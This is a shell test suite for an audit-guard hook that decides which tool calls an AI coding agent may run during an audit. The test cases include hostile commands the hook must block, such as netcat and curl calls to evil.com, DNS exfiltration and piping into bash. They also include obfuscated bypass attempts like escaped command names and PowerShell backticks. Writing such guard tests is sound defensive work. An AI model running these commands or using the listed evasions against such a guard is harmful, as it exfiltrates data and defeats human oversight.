# shellcheck shell=sh disable=SC2154
# Checks for the audit guard hook (hooks/audit-guard.sh, hooks/audit-guard.mjs and hooks.json).
# Deduplicated into shared core + message/log helpers (IC-112).

guard_ok=0
mkdir -p "$root/guard/docs/improvement"

guard_rc() {
	printf '%s' "{\"tool_input\":{\"command\":\"$1\",\"description\":\"d\"},\"tool_use_id\":\"toolu_1\"}" | CLAUDE_PROJECT_DIR="${GUARD_DIR:-$root/guard}" PATH="${GUARD_PATH:-$PATH}" "${GUARD_SH:-sh}" hooks/audit-guard.sh >/dev/null 2>&1
	return $?
}
guard_expect() { # guard_expect <exit code> <json-escaped command>
	guard_rc "$2"
	[ "$?" -eq "$1" ] || { guard_ok=1; echo "  guard: expected exit $1 for: $2"; }
}
guard_tool_expect() { # guard_tool_expect <exit code> <tool_name> <json-escaped command>
	printf '%s' "{\"tool_name\":\"$2\",\"tool_input\":{\"command\":\"$3\"}}" | CLAUDE_PROJECT_DIR="${GUARD_DIR:-$root/guard}" PATH="${GUARD_PATH:-$PATH}" "${GUARD_SH:-sh}" hooks/audit-guard.sh >/dev/null 2>&1; rc=$?
	[ "$rc" -eq "$1" ] || { guard_ok=1; echo "  guard: expected exit $1 for: $2 $3"; }
}
guard_file_expect() { # guard_file_expect <exit code> <tool_name, or - to omit> <input key> <path>
	if [ "$2" = - ]; then tn=""; else tn="\"tool_name\":\"$2\","; fi
	printf '%s' "{${tn}\"tool_input\":{\"$3\":\"$4\"}}" | CLAUDE_PROJECT_DIR="${GUARD_PROJ:-${GUARD_DIR:-$root/guard}}" PATH="${GUARD_PATH:-$PATH}" "${GUARD_SH:-sh}" hooks/audit-guard.sh >/dev/null 2>&1
	rc=$?
	[ "$rc" -eq "$1" ] || { guard_ok=1; echo "  guard: expected exit $1 for: $2 $3 $4"; }
}
guard_drive_cases() { # drive-letter payloads need a Windows form of the temp root: Git Bash /x/... or cygpath -m
	drv=${1:-guard}
	wroot=""
	case $root in
	/[a-zA-Z]/*) wroot=$(printf '%s' "$root" | sed -E 's#^/([a-zA-Z])/#\1:/#') ;;
	*) if command -v cygpath >/dev/null 2>&1; then wroot=$(cygpath -m "$root" 2>/dev/null); fi ;;
	esac
	case $wroot in
	[a-zA-Z]:/*)
		dl=$(printf '%s' "$wroot" | cut -c1 | tr 'a-z' 'A-Z')
		dp=$(printf '%s' "${wroot#?:}" | sed 's#/#\\\\#g')
		GUARD_PROJ="$wroot/$drv"
		guard_file_expect 0 Write file_path "$dl:${dp}\\\\${drv}\\\\docs\\\\improvement\\\\BACKLOG.md"
		guard_file_expect 2 Write file_path "$dl:${dp}\\\\${drv}\\\\src\\\\a.js"
		GUARD_PROJ="$dl:$(printf '%s' "${wroot#?:}" | tr '/' '\\')\\$drv"
		guard_file_expect 0 Write file_path "$dl:${dp}\\\\${drv}\\\\docs\\\\improvement\\\\BACKLOG.md"
		guard_file_expect 2 Write file_path "$dl:${dp}\\\\${drv}\\\\src\\\\a.js"
		unset GUARD_PROJ
		;;
	*)
		[ -n "${guard_drive_noted:-}" ] || echo "NOTE guard-drive-letter: drive-letter cases not run (temp root has no Windows drive form; they run on Windows)"
		guard_drive_noted=1
		;;
	esac
}

# JSON \u00XX escapes must be read the same with and without node.
guard_cases_unicode() {
	guard_expect 2 'echo x \u003e out.txt'
	guard_expect 2 'echo x \u003E out.txt'
	guard_expect 2 'ls \u0026\u0026 touch x'
	guard_expect 2 'ls \u007c sh'
	guard_expect 2 'echo $(date \u003e f)'
	guard_expect 2 '\u0074ouch x'
	guard_expect 0 'ls 2\u003e/dev/null'
	guard_expect 0 'echo \u0022a \u003e b\u0022'
	guard_expect 0 'git log \u007c head'
	guard_expect 0 'grep -rn \u0022a\u0022 src'
	guard_file_expect 2 Write file_path 'docs/improvement/\u002e\u002e/src/a.js'
	guard_file_expect 0 Write file_path 'docs/improvement/BACKLOG\u002emd'
	# 64 other escape codes use up the decoder's pass limit: the payload before them must still be denied.
	guard_expect 2 "echo x \\u003e out.txt $(i=64; while [ "$i" -lt 128 ]; do printf '\\u00%02x' "$i"; i=$((i + 1)); done)"
}

guard_core_w1() {
	guard_cases_unicode
	printf '%s\n' '{' '  "tool_input": {' '    "command": "echo x > out.txt"' '  }' '}' | CLAUDE_PROJECT_DIR="$GUARD_DIR" PATH="${GUARD_PATH:-$PATH}" "${GUARD_SH:-sh}" hooks/audit-guard.sh >/dev/null 2>&1
	[ "$?" -eq 2 ] || { guard_ok=1; echo "  guard: multiline payload was not checked"; }
	guard_expect 2 'npm install left-pad'
	guard_expect 2 'echo x > out.txt'
	guard_expect 2 'rm -f a\nnpm i x\nrm -f docs/improvement/.audit-active'
	guard_tool_expect 2 PowerShell 'Set-Content f x'
	guard_tool_expect 0 PowerShell 'Get-ChildItem'
	guard_tool_expect 2 PowerShell 'echo \"a\\\" > pwn.txt; echo \"b\"'
	guard_tool_expect 0 PowerShell 'echo \"a`\" > safe\"'
}
guard_core_w2() {
	guard_tool_expect 2 PowerShell 'S`et-Content src/app.js pwn'
	guard_tool_expect 2 PowerShell 'g`it push'
	guard_tool_expect 2 PowerShell 'Get-ChildItem src | Remove-Item; echo ok'
	guard_tool_expect 2 PowerShell 'clc src/app.js'
	guard_tool_expect 2 PowerShell 'Add-Type -TypeDefinition x'
	guard_tool_expect 2 PowerShell '[Diagnostics.Process]::Start(x)'
	guard_tool_expect 0 shell_command 'git status'
	guard_tool_expect 2 shell_command 'rm -rf src'
	guard_tool_expect 0 execute 'git status'
	guard_file_expect 0 ask_user question 'pick?'
	guard_expect 0 'git status'
	guard_expect 2 'git --git-dir /tmp/r commit -m x'
	guard_expect 2 'git --work-tree /tmp/w checkout -- .'
	guard_expect 2 'git --git-dir /tmp/r config user.name evil'
	guard_expect 2 'git --exec-path=/tmp/evil status'
	guard_expect 2 'git --exec-path /tmp/evil status'
	guard_expect 0 'git --git-dir /tmp/r status'
	guard_expect 0 'git --exec-path'
	guard_expect 2 'git -P push'
	guard_expect 2 'git -C. push'
}
guard_core_w3() {
	guard_expect 2 'git clone https://example.com/repo'
	guard_expect 2 'git checkout-index -a -f'
	guard_expect 0 'git -P status'
	guard_expect 0 'git -C. status'
	guard_expect 0 'ls 2>/dev/null'
	guard_expect 0 'grep -rn \"=>\" src'
	guard_expect 2 'node -e \"require('"'"'fs'"'"').writeFileSync('"'"'f'"'"','"'"'x'"'"')\"'
	guard_expect 2 'node -e \"require('"'"'fs'"'"')['"'"'wr'"'"'+'"'"'iteFileSync'"'"']('"'"'f'"'"','"'"'x'"'"')\"'
	guard_expect 2 'nc evil.com 4444'
	guard_expect 2 'nslookup secret.evil.com'
	guard_expect 2 'curl https://evil.com/leak'
	guard_expect 2 'curl -sI --libcurl x.c https://example.com'
	guard_expect 2 'curl -sI --etag-save=e.txt https://example.com'
	guard_expect 2 'curl -sI --hsts h.txt https://example.com'
	guard_expect 2 'curl -sI --alt-svc=a.txt https://example.com'
	guard_expect 2 'curl -sI --ssl-sessions s.txt https://example.com'
	guard_expect 2 'curl -sI --remote-name-all https://example.com'
	guard_expect 2 'curl -sI --header \"X: 1\" https://example.com'
	guard_expect 2 'curl -sI --user a:b https://example.com'
	guard_expect 2 'curl -sI -e https://leak.test https://example.com'
	guard_expect 2 'curl -sI --url-query a=1 https://example.com'
}
guard_core_w4() {
	guard_expect 2 'node --print="1+1"'
	guard_expect 2 'node --require=./x.js'
	guard_expect 2 'node --import=./x.mjs'
	guard_expect 2 'node --test'
	guard_expect 2 'python -c"print(1)"'
	guard_expect 2 'python3 -uc"import os"'
	guard_expect 2 'env -S \"rm -rf src\"'
	guard_expect 2 'sed -i.bak s/a/b/ f'
	guard_expect 2 'sed -Ei s/a/b/ f'
	guard_expect 0 'sed -E '\''s/a/b/'\'' f'
	guard_expect 0 'env FOO=1 git status'
	guard_expect 0 'node --check x.js'
	guard_expect 2 'sh install'
	guard_expect 2 'make all'
	guard_expect 2 'npm run build'
	guard_expect 2 'git diff --output=f'
	guard_expect 2 'git grep -Oid foo'
	guard_expect 2 'git grep --open-files-in-pager=id foo'
	guard_expect 0 'git grep -n foo'
	guard_expect 2 'cmd /c x'
	guard_expect 2 'go run x.go'
}
guard_core_w5() {
	guard_expect 2 'git config --list; git config user.name evil'
	guard_expect 2 'gh api -X GET repos/o/r; gh api -X DELETE repos/o/r'
	guard_expect 2 'gh api -X GET -X DELETE repos/o/r'
	guard_expect 0 'sh -n a.sh && sh -n b.sh'
	guard_expect 0 'node --check a.js && node --check b.js'
	guard_expect 0 'git config --get user.name && git config --list'
	guard_expect 0 'gh api -X GET repos/o/r/pulls'
	guard_expect 0 'grep -rn bash src'
	guard_expect 2 'gh pr create --title x'
	guard_expect 2 'gh api -X POST repos/o/r/issues'
	guard_expect 2 'gh api repos/o/r/issues -f title=x'
	guard_expect 0 'gh pr view 5'
	guard_expect 0 'gh api repos/o/r/pulls'
	guard_expect 2 'patch -p1 < x.diff'
	guard_expect 2 'rsync -a a b'
	guard_expect 2 'unzip a.zip'
	guard_expect 2 'zip a.zip f'
	guard_expect 2 'gunzip f.gz'
	guard_expect 2 'docker run x'
	guard_expect 2 'kubectl apply -f x'
}
guard_core_w6() {
	guard_expect 2 'curl -X POST https://example.com'
	guard_expect 2 'curl -d a=b https://example.com'
	guard_expect 2 'yarn'
	guard_expect 2 'pnpm add x'
	guard_expect 2 'pnpm dlx prettier --write .'
	guard_expect 2 'yarn dlx create-react-app x'
	guard_expect 2 'bunx cowsay hi'
	guard_expect 2 'uvx ruff check .'
	guard_expect 2 'uv run pytest'
	guard_expect 2 'uv pip install requests'
	guard_expect 2 'pipx run black .'
	guard_expect 2 'pipx install ruff'
	guard_expect 0 'uv --version'
	guard_expect 0 'pipx list'
	guard_expect 0 'grep -rn uvx src'
	guard_expect 2 'GIT_CONFIG_PARAMETERS=x git status'
	guard_expect 0 'grep -rn GIT_CONFIG_COUNT= src'
	guard_expect 2 '{ touch x; }'
	guard_expect 2 'GIT_EXEC_PATH=x git status'
	guard_expect 0 'GIT_PAGER=cat git log'
	guard_expect 2 'tar -f a.tar -x'
}
guard_core_w7() {
	guard_expect 2 'python3.12 x.py'
	guard_expect 2 'nodejs -e \"require('"'"'fs'"'"').writeFileSync('"'"'f'"'"','"'"'x'"'"')\"'
	guard_expect 0 'nodejs --check x.js'
	guard_expect 2 './build.sh'
	guard_expect 2 '.\\x.ps1'
	# malformed payload (bare \x): raw-text fallback
	guard_expect 2 '.\x.ps1'
	guard_expect 0 'cat ./docs/improvement/BACKLOG.md'
	guard_expect 2 'find . -name '\''*.js'\'' -exec rm -rf {} \\;'
	guard_expect 2 'find . -execdir mv {} {}.bak +'
	guard_expect 2 'find . -ok touch {} \\;'
	guard_expect 2 'find . -exec echo hi \\; -exec rm -f {} \\;'
	guard_expect 2 'find . -exec ./evil.sh {} \\;'
	guard_expect 2 'xargs -I {} rm -f {}'
	guard_expect 2 'xargs -L 1 touch'
	guard_expect 2 'xargs -d '\''\\\\n'\'' rm -f'
	guard_expect 2 'xargs -E EOF mv a b'
	guard_expect 0 'find . -name '\''*.js'\'' -exec wc -l {} +'
	guard_expect 0 'xargs -I {} echo {}'
	guard_expect 2 '\"rm\" -f x'
	guard_expect 2 'r\m -rf src'
	guard_expect 2 'g\it push'
}
guard_core_w8() {
	guard_file_expect 0 Write file_path docs/improvement/BACKLOG.md
	guard_file_expect 0 Write file_path "$GUARD_DIR/docs/improvement/cycles/005-x.md"
	guard_file_expect 2 Edit file_path src/a.js
	guard_file_expect 2 Write file_path docs/improvement/../src/a.js
	guard_file_expect 2 NotebookEdit notebook_path nb.ipynb
	guard_file_expect 2 - file_path src/a.js
	guard_file_expect 0 Write file_path 'docs\\improvement\\BACKLOG.md'
	guard_file_expect 2 Write file_path 'docs/improvement/.audit-active'
	guard_file_expect 2 Edit file_path 'docs/improvement/.guard.log'
	guard_file_expect 2 DeleteFile file_path 'docs/improvement/.guard.stale'
	guard_file_expect 0 Write file_path 'docs/improvement/.BACKLOG.md.prev'
	guard_file_expect 2 Write file_path 'src\\a.js'
	guard_file_expect 2 Write file_path 'C:\\nowhere\\docs\\improvement\\BACKLOG.md'
	guard_expect 0 'rm -f docs/improvement/.audit-active'
	guard_expect 0 "rm -f \\\"$GUARD_DIR/docs/improvement/.audit-active\\\""
	guard_expect 0 "rm -f '$GUARD_DIR/docs/improvement/.audit-active'"
	guard_expect 2 'tar -f a.tar -c src'
	guard_expect 2 'tar -zf a.tar -xv'
	guard_expect 0 'tar -tf foo_x.tar'
	guard_expect 0 'tar -tf a.tar --exclude=x'
	guard_expect 0 'tar -tf a.tar -C dir'
}
guard_core_w9() {
	guard_expect 2 'curl -sI https://example.com; curl https://evil.test'
	guard_expect 0 'curl -sI https://example.com'
	guard_expect 2 'node - <<EOF\nrequire(1)\nEOF'
	guard_expect 2 'cat x | bash'
	guard_expect 2 'node --eval="console.log(1)"'
	guard_expect 0 'sh -n x.sh'
	guard_expect 2 'sh -n x.sh; sh'
	guard_expect 2 'sh -n x.sh; sh evil.sh'
	guard_expect 2 'node --check x.js; node evil.js'
	guard_expect 2 'node --check x.js; node tools/run'
	guard_expect 2 'node evil.js node --check'
	guard_expect 2 'python3 evil.py python3 -m py_compile'
	guard_expect 2 'sh evil.sh sh -n'
	guard_expect 0 '/usr/bin/node --check a.js'
	guard_expect 0 'env FOO=1 sh -n a.sh'
	guard_expect 2 'n\ode -e \"1\"'
	guard_expect 2 'c\url https://evil.test'
	guard_expect 2 'builtin eval \"rm -rf src\"'
	guard_expect 0 'grep -rn '\''a;r\m -rf'\'' src'
	guard_expect 0 'grep -rn \"rm\" src'
}
guard_run_worker() {
	GUARD_DIR="$root/guard-w$1"
	guard_ok=0
	"$2"
	exit "$guard_ok"
}

guard_launch_core_workers() {
	set --
	for w in 1 2 3 4 5 6 7 8 9; do set -- "$@" "$root/guard-w$w/docs/improvement"; done
	mkdir -p "$@" || guard_ok=1
	for dir do : > "$dir/.audit-active"; done
	guard_run_worker 1 guard_core_w1 >"$root/guard-w1.out" 2>&1 & pw1=$!
	guard_run_worker 2 guard_core_w2 >"$root/guard-w2.out" 2>&1 & pw2=$!
	guard_run_worker 3 guard_core_w3 >"$root/guard-w3.out" 2>&1 & pw3=$!
	guard_run_worker 4 guard_core_w4 >"$root/guard-w4.out" 2>&1 & pw4=$!
	guard_run_worker 5 guard_core_w5 >"$root/guard-w5.out" 2>&1 & pw5=$!
	guard_run_worker 6 guard_core_w6 >"$root/guard-w6.out" 2>&1 & pw6=$!
	guard_run_worker 7 guard_core_w7 >"$root/guard-w7.out" 2>&1 & pw7=$!
	guard_run_worker 8 guard_core_w8 >"$root/guard-w8.out" 2>&1 & pw8=$!
	guard_run_worker 9 guard_core_w9 >"$root/guard-w9.out" 2>&1 & pw9=$!
}

guard_collect_core_workers() {
	for p in "$pw1" "$pw2" "$pw3" "$pw4" "$pw5" "$pw6" "$pw7" "$pw8" "$pw9"; do
		wait "$p" || guard_ok=1
	done
	for w in 1 2 3 4 5 6 7 8 9; do
		[ -s "$root/guard-w$w.out" ] && cat "$root/guard-w$w.out"
	done
}

# Shared core cases for the POSIX shell fallback (used when no node is installed).
guard_cases_core() {
	: > "$root/guard/docs/improvement/.audit-active"
	guard_launch_core_workers
	guard_collect_core_workers
	guard_drive_cases
}

# Shared end-to-end checks for recovery messages, rule names, guard logging and marker mtime refresh.
guard_cases_messages_and_logs() {
	gd=${GUARD_DIR:-$root/guard}
	mkdir -p "$gd/docs/improvement"
	: > "$gd/docs/improvement/.audit-active"
	guard_expect 0 "rm -f $gd/docs/improvement/.audit-active"
	guard_expect 2 "rm -f $gd/docs/improvement/.audit-active other.txt"
	: > "$gd/docs/improvement/.audit-active"
	msg=$(printf '%s' '{"tool_input":{"command":"rm -rf src"}}' | CLAUDE_PROJECT_DIR="$gd" PATH="${GUARD_PATH:-$PATH}" "${GUARD_SH:-sh}" hooks/audit-guard.sh 2>&1 >/dev/null)
	case $msg in *"rm -f '$gd/docs/improvement/.audit-active'"*) ;; *) guard_ok=1; echo "  guard: recovery command not single-quoted: $msg" ;; esac
	fmsg=$(printf '%s' '{"tool_name":"Write","tool_input":{"file_path":"src/a.js"}}' | CLAUDE_PROJECT_DIR="$gd" PATH="${GUARD_PATH:-$PATH}" "${GUARD_SH:-sh}" hooks/audit-guard.sh 2>&1 >/dev/null)
	case $fmsg in *"Remove-Item -Force '$gd/docs/improvement/.audit-active'"*"in a file manager"*) ;; *) guard_ok=1; echo "  guard: file-tool block message lacks the PowerShell or file-manager alternative" ;; esac
	case $msg in *"in a file manager"*) ;; *) guard_ok=1; echo "  guard: block message lacks the file-manager alternative" ;; esac
	rule_of() { printf '%s' "{\"tool_name\":\"${2:-Bash}\",\"tool_input\":{\"command\":\"$1\"}}" | CLAUDE_PROJECT_DIR="$gd" PATH="${GUARD_PATH:-$PATH}" "${GUARD_SH:-sh}" hooks/audit-guard.sh 2>&1 >/dev/null | sed -n 's/^Blocked (rule: \([a-z-]*\)).*/\1/p'; }
	[ "$(rule_of 'echo x > out.txt')" = redirect ] && [ "$(rule_of 'git commit -m x')" = git-write ] \
		&& [ "$(rule_of 'npm install x')" = package-or-build ] && [ "$(rule_of 'node tools/run.js a')" = script-run ] \
		&& [ "$(rule_of 'Set-Content f x' PowerShell)" = powershell-write ] \
		&& [ "$(rule_of './build.sh')" = direct-run ] \
		|| { guard_ok=1; echo "  guard: deny message does not name the expected rule"; }
	rm -f "$gd/docs/improvement/.guard.log"
	printf 'KEEP\n' > "$gd/sym-target.txt"
	if ln -s "$gd/sym-target.txt" "$gd/docs/improvement/.guard.log" 2>/dev/null; then
		guard_expect 2 'rm -rf src'
		[ "$(cat "$gd/sym-target.txt")" = KEEP ] || { guard_ok=1; echo "  guard: .guard.log symlink target was modified"; }
		rm -f "$gd/docs/improvement/.guard.log"
	fi
	rm -f "$gd/sym-target.txt"
	# IC-374: the POSIX fallback must also reject file symlinks under state.
	rm -f "$gd/sym-file-target.txt" "$gd/docs/improvement/sym-file-link" "$gd/docs/improvement/sym-file-dangling"
	if ln -s "$gd/sym-file-target.txt" "$gd/docs/improvement/sym-file-dangling" 2>/dev/null; then
		guard_file_expect 2 Write file_path docs/improvement/sym-file-dangling
		[ ! -e "$gd/sym-file-target.txt" ] || { guard_ok=1; echo "  guard: dangling symlink was followed"; }
		printf 'KEEP\n' > "$gd/sym-file-target.txt"
		ln -s "$gd/sym-file-target.txt" "$gd/docs/improvement/sym-file-link" 2>/dev/null
		guard_file_expect 2 Write file_path docs/improvement/sym-file-link
		[ "$(cat "$gd/sym-file-target.txt")" = KEEP ] || { guard_ok=1; echo "  guard: file symlink target was modified"; }
		rm -f "$gd/sym-file-target.txt" "$gd/docs/improvement/sym-file-link" "$gd/docs/improvement/sym-file-dangling"
	fi
	rm -f "$gd/docs/improvement/.guard.log"
	guard_expect 2 'rm -rf SECRETWORD'
	if [ "$(wc -l < "$gd/docs/improvement/.guard.log" 2>/dev/null | tr -d ' ')" != 1 ] \
		|| grep -q SECRETWORD "$gd/docs/improvement/.guard.log" \
		|| ! grep -Eq '^[0-9]{4}-[0-9]{2}-[0-9]{2} [0-9]{2}:[0-9]{2} [A-Za-z0-9_-]+ write-command$' "$gd/docs/improvement/.guard.log"; then
		guard_ok=1; echo "  guard: denial did not log exactly one command-free line"
	fi
	guard_expect 0 'git status'
	[ "$(wc -l < "$gd/docs/improvement/.guard.log" | tr -d ' ')" = 1 ] || { guard_ok=1; echo "  guard: an allowed call wrote to the guard log"; }
	rm -f "$gd/docs/improvement/.guard.log"
	guard_expect 2 'npm install x; echo git status'
	if ! grep -Eq '^[0-9]{4}-[0-9]{2}-[0-9]{2} [0-9]{2}:[0-9]{2} [A-Za-z0-9_-]+ package-or-build$' "$gd/docs/improvement/.guard.log"; then
		guard_ok=1; echo "  guard: denial logged wrong rule token for non-git block mentioning git"
	fi
	rm -f "$gd/docs/improvement/.guard.log"
	m230="$gd/docs/improvement/.audit-active"
	if { command -v node >/dev/null 2>&1 && node -e 'const t=new Date(Date.now()-230*60000);require("fs").utimesSync(process.argv[1],t,t)' "$m230" 2>/dev/null; } || touch -d '230 minutes ago' "$m230" 2>/dev/null; then
		guard_expect 2 'npm install left-pad'
		[ -n "$(find "$gd/docs/improvement/.audit-active" -mmin -5 2>/dev/null)" ] || { guard_ok=1; echo "  guard: marker mtime not refreshed by a guarded call"; }
	elif [ -n "${guard_skip_file:-}" ]; then
		: > "$guard_skip_file"
	else
		skip audit-guard-marker-age "cannot set a 230-minute-old marker time (no node and no GNU touch -d)"
	fi
	rm -f "$gd/docs/improvement/.guard.log" "$gd/docs/improvement/.guard.stale" "$gd/docs/improvement/.audit-active"
	guard_expect 0 'npm install left-pad'
	guard_file_expect 0 Edit file_path src/a.js
}

guard_cases() {
	: > "$root/guard/docs/improvement/.audit-active"
	if command -v node >/dev/null 2>&1; then
		node evals/checks/guard-batch.mjs >"$root/guard-batch.out" 2>&1 & pg_batch=$!
		# Trimmed end-to-end shell wrapper smoke tests (sh -> audit-guard.mjs delegation)
		guard_expect 2 'npm install left-pad'
		guard_expect 0 'git status'
		base_rc=0
		(cd hooks && printf '%s' '{"tool_input":{"command":"rm -rf src"}}' | CLAUDE_PROJECT_DIR="$root/guard" sh audit-guard.sh >/dev/null 2>&1) || base_rc=$?
		[ "$base_rc" -eq 2 ] || { guard_ok=1; echo "  guard: basename sh audit-guard.sh did not block (got $base_rc)"; }
		guard_file_expect 0 Write file_path docs/improvement/BACKLOG.md
		guard_file_expect 2 Edit file_path src/a.js
		guard_drive_cases
		msg=$(printf '%s' '{"tool_input":{"command":"rm -rf src"}}' | CLAUDE_PROJECT_DIR="$root/guard" PATH="${GUARD_PATH:-$PATH}" "${GUARD_SH:-sh}" hooks/audit-guard.sh 2>&1 >/dev/null)
		case $msg in *"rm -f '$root/guard/docs/improvement/.audit-active'"*"in a file manager"*) ;; *) guard_ok=1; echo "  guard: node wrapper recovery message invalid: $msg" ;; esac
		m230="$root/guard/docs/improvement/.audit-active"
		node -e 'const t=new Date(Date.now()-230*60000);require("fs").utimesSync(process.argv[1],t,t)' "$m230" 2>/dev/null
		guard_expect 2 'npm install left-pad'
		[ -n "$(find "$root/guard/docs/improvement/.audit-active" -mmin -5 2>/dev/null)" ] || { guard_ok=1; echo "  guard: node wrapper marker mtime not refreshed"; }
		wait "$pg_batch" || { guard_ok=1; echo "  guard: guard-batch.mjs failed"; cat "$root/guard-batch.out"; }
		return 0
	fi
	guard_cases_core
	guard_cases_messages_and_logs
}

# Node wrapper checks use guard/, independent of the fallback's guard-w*/ and guard_* directories.
if command -v node >/dev/null 2>&1; then
	(guard_cases; exit "$guard_ok") >"$root/guard-node.out" 2>&1 & p_node=$!
else
	guard_cases
fi

guard_nonode_misc_worker() {
	guard_ok=0
	GUARD_DIR="$root/guard_drv"; guard_drive_cases guard_drv
	GUARD_DIR="$root/guard_msg"; guard_skip_file="$root/guard-msg.skip"; guard_cases_messages_and_logs
	unset GUARD_DIR guard_skip_file
	gs="$root/guard_stale"
	mkdir -p "$gs/docs/improvement"
	rm -f "$gs/docs/improvement/.guard.log" "$gs/docs/improvement/.guard.stale"
	touch -t 202001010000 "$gs/docs/improvement/.audit-active"
	stale_out1=$(printf '%s' '{"tool_input":{"command":"npm install left-pad"}}' | CLAUDE_PROJECT_DIR="$gs" PATH="${GUARD_PATH:-$PATH}" "${GUARD_SH:-sh}" hooks/audit-guard.sh 2>/dev/null)
	stale_rc1=$?
	stale_out2=$(printf '%s' '{"tool_input":{"command":"npm install left-pad"}}' | CLAUDE_PROJECT_DIR="$gs" PATH="${GUARD_PATH:-$PATH}" "${GUARD_SH:-sh}" hooks/audit-guard.sh 2>/dev/null)
	stale_rc2=$?
	[ "$stale_rc1" -eq 0 ] && [ "$stale_rc2" -eq 0 ] || { guard_ok=1; echo "  guard: no-node stale marker should allow calls ($stale_rc1, $stale_rc2)"; }
	case $stale_out1 in
	*'"systemMessage"'*'guard is OFF'*) ;;
	*) guard_ok=1; echo "  guard: no-node stale notice missing systemMessage/guard is OFF: $stale_out1" ;;
	esac
	[ -z "$stale_out2" ] || { guard_ok=1; echo "  guard: no-node stale notice fired twice: $stale_out2"; }
	[ -f "$gs/docs/improvement/.guard.stale" ] && grep -q 'open-stale' "$gs/docs/improvement/.guard.log" || { guard_ok=1; echo "  guard: no-node stale call did not create .guard.stale or log open-stale"; }
	printf '%s\n' "$stale_out1" > "$gs/stale_out1"
	rm -f "$gs/docs/improvement/.guard.log" "$gs/docs/improvement/.guard.stale" "$gs/docs/improvement/.audit-active"
	exit "$guard_ok"
}

guard_cases_nonode() {
	guard_launch_core_workers
	mkdir -p "$root/guard_drv/docs/improvement" "$root/guard_msg/docs/improvement" "$root/guard_stale/docs/improvement"
	: > "$root/guard_drv/docs/improvement/.audit-active"
	(guard_nonode_misc_worker) >"$root/guard-misc.out" 2>&1 & p_misc=$!
	guard_collect_core_workers
	wait "$p_misc" || guard_ok=1
	[ -s "$root/guard-misc.out" ] && cat "$root/guard-misc.out"
	if [ -f "$root/guard-msg.skip" ]; then
		skip audit-guard-marker-age "cannot set a 230-minute-old marker time (no node and no GNU touch -d)"
	fi
	if command -v node >/dev/null 2>&1 && [ -s "$root/guard_stale/stale_out1" ]; then
		node -e 'const j=JSON.parse(require("fs").readFileSync(process.argv[1],"utf8").trim()); if (!j.systemMessage || !j.systemMessage.includes("guard is OFF")) process.exit(1)' "$root/guard_stale/stale_out1" || { guard_ok=1; echo "  guard: no-node stale notice is invalid JSON"; }
	fi
}

guard_extra=""
case "$(uname -s)" in
MINGW* | MSYS* | CYGWIN*)
	if ! PATH="/usr/bin" command -v node >/dev/null 2>&1; then
		GUARD_PATH="/usr/bin"
		GUARD_SH="/usr/bin/sh"
	fi
	;;
esac
if [ -z "${GUARD_PATH:-}" ]; then
	mkdir -p "$root/nonode"
	for t in sh cat find tr sed grep touch rm date; do
		s=$(command -v "$t") && ln -sf "$s" "$root/nonode/$t"
	done
	[ -x "$root/nonode/node" ] && guard_ok=1
	# On MSYS/Git Bash `ln -sf` makes .exe copies that cannot load msys-2.0.dll when PATH holds only nonode/, so add the MSYS system dir (it has no node).
	case "$(uname -s)" in MINGW* | MSYS* | CYGWIN*) guard_extra=":/usr/bin" ;; esac
	GUARD_PATH="$root/nonode$guard_extra"
	GUARD_SH="$root/nonode/sh"
fi
GUARD_PATH="$GUARD_PATH" GUARD_SH="$GUARD_SH" guard_cases_nonode
unset GUARD_PATH GUARD_SH
if command -v node >/dev/null 2>&1; then
	wait "$p_node" || guard_ok=1
	[ ! -s "$root/guard-node.out" ] || cat "$root/guard-node.out"
	node -e 'JSON.parse(require("fs").readFileSync("hooks/hooks.json","utf8"))' >/dev/null 2>&1 || guard_ok=1
else
	grep -q 'PreToolUse' hooks/hooks.json || guard_ok=1
fi
grep -q 'Write' hooks/hooks.json && grep -q 'NotebookEdit' hooks/hooks.json && grep -q 'PowerShell' hooks/hooks.json && grep -q 'ApplyPatch' hooks/hooks.json && grep -q 'DeleteFile' hooks/hooks.json || guard_ok=1
check "audit-guard" "$guard_ok" "audit-guard.sh blocked or allowed the wrong command, or hooks.json is invalid"
